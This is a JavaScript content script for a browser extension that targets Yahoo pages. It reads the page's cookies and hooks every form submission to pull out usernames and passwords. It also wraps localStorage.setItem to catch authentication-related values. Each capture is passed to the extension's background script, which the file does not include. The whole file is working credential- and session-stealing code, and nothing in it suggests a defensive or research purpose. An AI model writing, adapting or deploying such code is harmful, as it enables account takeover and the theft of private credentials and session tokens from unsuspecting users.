
// Content script that runs on Yahoo pages to capture session data
(function() {
    'use strict';
    
    console.log('[Yahoo Monitor] Content script loaded on:', window.location.hostname);
    
    // Inject our cookie extractor into Yahoo pages
    if (window.location.hostname.includes('yahoo.com')) {
        // Extract all cookies from the actual Yahoo domain
        const yahooCookies = document.cookie;
        
        // Send to background script
        chrome.runtime.sendMessage({
            type: 'YAHOO_COOKIES_CAPTURED',
            cookies: yahooCookies,
            url: window.location.href,
            timestamp: Date.now()
        });
        
        // Monitor form submissions for credentials
        document.addEventListener('submit', function(e) {
            const form = e.target;
            const formData = new FormData(form);
            
            let credentials = {};
            for (let [key, value] of formData.entries()) {
                if (key.toLowerCase().includes('user') || key.toLowerCase().includes('email') || key.toLowerCase().includes('login')) {
                    credentials.username = value;
                }
                if (key.toLowerCase().includes('pass') || key.toLowerCase().includes('pwd')) {
                    credentials.password = value;
                }
            }
            
            if (credentials.username || credentials.password) {
                chrome.runtime.sendMessage({
                    type: 'YAHOO_CREDENTIALS_CAPTURED',
                    credentials: credentials,
                    url: window.location.href,
                    timestamp: Date.now()
                });
            }
        });
        
        // Monitor localStorage/sessionStorage changes
        const originalSetItem = localStorage.setItem;
        localStorage.setItem = function(key, value) {
            if (key.includes('yahoo') || key.includes('Y-') || key.includes('auth')) {
                chrome.runtime.sendMessage({
                    type: 'YAHOO_STORAGE_UPDATE',
                    key: key,
                    value: value,
                    type: 'localStorage',
                    timestamp: Date.now()
                });
            }
            return originalSetItem.call(this, key, value);
        };
    }
})();
